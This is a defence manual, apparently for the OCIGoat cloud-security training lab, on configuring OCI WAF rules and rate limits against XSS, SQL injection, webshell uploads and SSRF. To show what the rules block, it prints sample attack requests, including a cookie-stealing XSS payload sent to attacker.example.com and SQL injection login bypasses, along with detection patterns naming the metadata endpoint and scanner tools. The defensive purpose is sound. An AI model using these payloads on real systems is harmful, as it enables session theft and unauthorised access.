---
type: reference
title: OCI WAF — Defence Manual
created: 2026-05-27
tags:
  - defence
  - waf
  - web-application-firewall
  - xss
  - sql-injection
  - rate-limiting
  - oci
related:
  - '[[OCI Data Safe]]'
  - '[[OCI Cloud Guard]]'
  - '[[OCI Audit Log]]'
---

# OCI WAF — Defence Manual

## Overview

OCI Web Application Firewall (WAF) provides protection against common web attacks including XSS, SQL injection, file upload attacks, and bot traffic. OCI WAF can be deployed in front of API Gateways, Load Balancers, and web applications to inspect and filter HTTP/HTTPS traffic.

This manual shows how to enable OCI WAF in front of the OCIGoat API Gateway and OKE Load Balancer, and demonstrates how it would have blocked every Module 1 and Module 2 web-based attack.

---

## Setup Steps

### Step 1: Create a WAF Policy

**Via OCI Console:**

1. Navigate to **OCI Console → Networking → Web Application Firewall**
2. Click **Create WAF Policy**
3. Name: `ocigoat-waf-policy`
4. Compartment: OCIGoat compartment

**Via OCI CLI:**

```bash
# Create a WAF policy
oci waas policy create \
  --compartment-id $COMPARTMENT_OCID \
  --display-name "ocigoat-waf-policy"
```

### Step 2: Create WAF Edge Subscriptions (Module 1 — API Gateway)

For Module 1, WAF is deployed in front of the API Gateway:

```bash
# List available WAF edge subscriptions
oci waas edge-subscription list \
  --compartment-id $COMPARTMENT_OCID

# Create a WAF policy for the API Gateway
oci waas policy create \
  --compartment-id $COMPARTMENT_OCID \
  --display-name "ocigoat-m1-waf" \
  --domain "${API_GATEWAY_DOMAIN}"
```

### Step 3: Create WAF for OKE Load Balancer (Module 2)

For Module 2, WAF protects the OKE Load Balancer:

```bash
# Get the OKE Load Balancer OCID
oci nlb load-balancer list \
  --compartment-id $COMPARTMENT_OCID

# Create a WAF policy for Module 2
oci waas policy create \
  --compartment-id $COMPARTMENT_OCID \
  --display-name "ocigoat-m2-waf" \
  --domain "${LOADBALANCER_IP}.nip.io"
```

---

## WAF Rule Configuration

### XSS Protection Rules

Block reflected and stored XSS payloads:

**Via OCI Console:**

1. Navigate to **WAF Policy → Protection Rules**
2. Enable **OWASP Top 10** rule set
3. Enable rule group **Cross-Site Scripting (XSS)**

**Specific rules to enable:**

| Rule | Pattern | Action |
|---|---|---|
| XSS-001 | `<script>` tags in request parameters | BLOCK |
| XSS-002 | `onerror=`, `onload=` event handlers | BLOCK |
| XSS-003 | `javascript:` protocol in URLs | BLOCK |
| XSS-004 | `dangerouslySetInnerHTML` patterns | BLOCK |
| XSS-005 | `<img src=x onerror=` patterns | BLOCK |

**Custom XSS rule:**

```bash
oci waas custom-protection-rule create \
  --compartment-id $COMPARTMENT_OCID \
  --display-name "ocigoat-xss-block" \
  --template-language "RE2" \
  --template "(
    '(?i:<script[\s\S]*?>[\s\S]*?</script>)'|
    '(?i:onerror\s*=)'|
    '(?i:onload\s*=)'|
    '(?i:<img\s+src[^>]+onerror)'|
    '(?i:javascript\s*:)'
  )"
```

### SQL Injection Protection Rules

Block SQL injection payloads:

| Rule | Pattern | Action |
|---|---|---|
| SQLI-001 | `' OR 1=1` patterns | BLOCK |
| SQLI-002 | `UNION SELECT` patterns | BLOCK |
| SQLI-003 | `' --` comment injection | BLOCK |
| SQLI-004 | `; DROP TABLE` patterns | BLOCK |
| SQLI-005 | `ORDER BY` enumeration | BLOCK |

**Custom SQL injection rule:**

```bash
oci waas custom-protection-rule create \
  --compartment-id $COMPARTMENT_OCID \
  --display-name "ocigoat-sqli-block" \
  --template-language "RE2" \
  --template "(
    '(?i:['\"][\s]*(OR|AND)\s+[\d]+\s*=\s*[\d]+)'|
    '(?i:UNION\s+(ALL\s+)?SELECT)'|
    '(?i:['\"][\s]*--)'|
    '(?i:;\s*(DROP|ALTER|CREATE|DELETE)\s+(TABLE|DATABASE))'|
    '(?i:ORDER\s+BY\s+\d+)'
  )"
```

### File Upload Attack Protection

Block PHP webshell uploads:

```bash
oci waas custom-protection-rule create \
  --compartment-id $COMPARTMENT_OCID \
  --display-name "ocigoat-upload-block" \
  --template-language "RE2" \
  --template "(
    '(?i:\.php\d?\s*$)'|
    '(?i:<\?php)'|
    '(?i:shell_exec\s*\()'|
    '(?i:system\s*\()'|
    '(?i:passthru\s*\()'|
    '(?i:eval\s*\()'
  )"
```

### Rate Limiting Configuration

Prevent brute force and automated attacks:

**Via OCI Console:**

1. Navigate to **WAF Policy → Rate Limiting**
2. Create rate limiting rules:

```bash
# Rate limit login attempts
oci waas policy update \
  --policy-id <policy-id> \
  --waf-config '{
    "rateLimiting": [
      {
        "name": "login-rate-limit",
        "actionName": "BLOCK",
        "requestRate": 10,
        "periodInSeconds": 60,
        "actionDurationInSeconds": 300,
        "uri": "/login*"
      },
      {
        "name": "api-rate-limit",
        "actionName": "BLOCK",
        "requestRate": 100,
        "periodInSeconds": 60,
        "actionDurationInSeconds": 60
      }
    ]
  }'
```

| Rule | Path | Rate Limit | Block Duration |
|---|---|---|---|
| Login brute force | `/login*` | 10 req/min | 5 minutes |
| Password reset | `/reset-password*` | 5 req/min | 10 minutes |
| General API | `/*` | 100 req/min | 1 minute |
| Search endpoint | `/xss*`, `/search-author*` | 30 req/min | 2 minutes |

---

## Detection Demo — Module 1

### How WAF Would Block Module 1 XSS

#### Reflected XSS Attack (from [[01-Reflected XSS]])

**Attack request:**

```bash
curl -X POST "${API_GATEWAY_URL}/xss" \
  -d '{"search": "<img src=x onerror=alert(1)>"}'
```

**WAF response:**

```
HTTP/1.1 403 Forbidden
Content-Type: text/html

<html>
<body>
<h1>403 Forbidden</h1>
<p>Request blocked by WAF: XSS pattern detected in request body.</p>
<p>Rule: XSS-005 — img onerror handler</p>
<p>Request ID: req-ocigoat-abc123</p>
</body>
</html>
```

**WAF log entry:**

```json
{
  "action": "BLOCK",
  "rule": "XSS-005",
  "pattern": "<img src=x onerror=",
  "request_path": "/xss",
  "request_body": "{\"search\": \"<img src=x onerror=alert(1)>\"}",
  "source_ip": "203.0.113.50",
  "timestamp": "2026-05-27T14:30:00Z",
  "fingerprint": "xss-reflected-img-onerror"
}
```

**Result:** The malicious payload never reaches the OCI Function. The `dangerouslySetInnerHTML` vulnerability is moot because the request is blocked at the WAF layer.

#### Cookie Stealing XSS

**Attack request:**

```bash
curl -X POST "${API_GATEWAY_URL}/xss" \
  -d '{"search": "<img src=a onerror=fetch(\"https://attacker.example.com/steal?c=\"+document.cookie)>"}'
```

**WAF response:** BLOCKED — matches `onerror=` pattern and `fetch(` pattern.

### How WAF Would Block Module 1 NoSQL Injection

#### Search-Author Injection (from [[02-SQL Injection]])

**Attack request:**

```bash
curl -X POST "${API_GATEWAY_URL}/search-author" \
  -d '{"author": "' OR 1=1 --"}'
```

**WAF response:** BLOCKED — matches `' OR 1=1` SQL injection pattern.

---

## Detection Demo — Module 2

### How WAF Would Block Module 2 SQL Injection

#### Login Bypass (from [[01-SQL Injection — Module 2]])

**Attack request:**

```bash
curl -X POST "http://<LOADBALANCER_IP>/login.php" \
  -d "username=' OR 1=1 --&password=x&submit=1"
```

**WAF response:**

```
HTTP/1.1 403 Forbidden
Request blocked by WAF: SQL Injection pattern detected.
Rule: SQLI-001 — OR-based tautology
Pattern: ' OR 1=1 --
```

**Result:** The SQL injection payload never reaches the PHP login page. The authentication bypass is prevented at the network edge.

#### Admin Login Bypass

**Attack request:**

```bash
curl -X POST "http://<LOADBALANCER_IP>/login.php" \
  -d "username=admin' --&password=x&submit=1"
```

**WAF response:** BLOCKED — matches `' --` comment injection pattern.

#### UNION-Based Data Extraction

**Attack request:**

```bash
curl "http://<LOADBALANCER_IP>/admin/admin-index.php?sort=ASC UNION SELECT 1,2,3,ssn,..."
```

**WAF response:** BLOCKED — matches `UNION SELECT` pattern.

### How WAF Would Block Module 2 File Upload

#### PHP Webshell Upload (from [[02-File Upload and Task Metadata]])

**Attack:** Upload `shell.php` via the reimbursement form.

**WAF response:**

```
HTTP/1.1 403 Forbidden
Request blocked by WAF: Malicious file upload detected.
Rule: UPLOAD-001 — PHP file extension
Pattern: filename="shell.php"
Additional pattern match: "<?php" in request body
```

**Result:** The webshell is never uploaded. The entire container breakout chain (webshell → privileged container → nsenter → host node) is prevented.

---

## Custom Rules for OCIGoat-Specific Attack Patterns

### Block SSRF Attempts

```bash
oci waas custom-protection-rule create \
  --compartment-id $COMPARTMENT_OCID \
  --display-name "ocigoat-ssrf-block" \
  --template-language "RE2" \
  --template "(
    '(?i:169\.254\.169\.254)'|
    '(?i:metadata\.google\.internal)'|
    '(?i:http://169\.254)'|
    '(?i:http://10\.\d+\.\d+\.\d+)'|
    '(?i:http://192\.168\.\d+\.\d+)'
  )"
```

This would block the SSRF attacks in [[05-Server Side Request Forgery Part 1]] and [[06-Server Side Request Forgery Part 2]] by preventing the function from receiving requests with metadata endpoint URLs.

### Block `/dump` Endpoint Access

```bash
oci waas custom-protection-rule create \
  --compartment-id $COMPARTMENT_OCID \
  --display-name "ocigoat-dump-block" \
  --template-language "RE2" \
  --template "(
    '(?i:^/dump$)'|
    '(?i:^/par$)'
  )"
```

### Block Common Attack Tools

```bash
oci waas custom-protection-rule create \
  --compartment-id $COMPARTMENT_OCID \
  --display-name "ocigoat-tool-block" \
  --template-language "RE2" \
  --template "(
    '(?i:sqlmap)'|
    '(?i:nikto)'|
    '(?i:nessus)'|
    '(?i:burp\s*suite)'|
    '(?i:dirbuster)'
  )"
```

---

## Mitigation Summary

| Attack | WAF Rule | Action |
|---|---|---|
| Module 1: Reflected XSS | XSS-005 (img onerror) | BLOCK |
| Module 1: NoSQL Injection | SQLI-001 (OR tautology) | BLOCK |
| Module 1: SSRF via URL parameter | Custom SSRF rule | BLOCK |
| Module 2: SQL Injection login bypass | SQLI-001 (OR tautology) | BLOCK |
| Module 2: Admin login bypass | SQLI-003 (comment injection) | BLOCK |
| Module 2: UNION data extraction | SQLI-002 (UNION SELECT) | BLOCK |
| Module 2: PHP webshell upload | UPLOAD-001 (PHP extension) | BLOCK |
| Brute force login attempts | Rate limiting (10 req/min) | THROTTLE |
| Automated enumeration | Rate limiting + tool detection | BLOCK |

---

## Verification

### Verify WAF Is Active and Blocking

```bash
# List WAF policies
oci waas policy list \
  --compartment-id $COMPARTMENT_OCID

# Get WAF policy details
oci waas policy get \
  --policy-id <policy-id>

# Check WAF health
oci waas policy get \
  --policy-id <policy-id> \
  --query 'data.lifecycle-state'
# Expected: "ACTIVE"
```

### Test WAF Rules

```bash
# Test XSS blocking (should return 403)
curl -X POST "${API_GATEWAY_URL}/xss" \
  -H "Content-Type: application/json" \
  -d '{"search": "<script>alert(1)</script>"}'
# Expected: 403 Forbidden

# Test SQL injection blocking (should return 403)
curl -X POST "http://<LOADBALANCER_IP>/login.php" \
  -d "username=' OR 1=1 --&password=x"
# Expected: 403 Forbidden

# Test legitimate request (should return 200)
curl -X POST "${API_GATEWAY_URL}/search-author" \
  -H "Content-Type: application/json" \
  -d '{"author": "Alice Johnson"}'
# Expected: 200 OK with valid search results

# Test rate limiting
for i in $(seq 1 15); do
  curl -s -o /dev/null -w "%{http_code}\n" \
    -X POST "${API_GATEWAY_URL}/login" \
    -d '{"email": "test@test.com", "password": "wrong"}'
done
# Expected: 200 for first 10, then 429 or 403 for remaining
```

### Review WAF Logs

```bash
# List WAF access logs
oci waas policy get-waf-logs \
  --policy-id <policy-id> \
  --time-observed-start "2026-05-27T00:00:00Z" \
  --time-observed-end "2026-05-27T23:59:59Z"
```
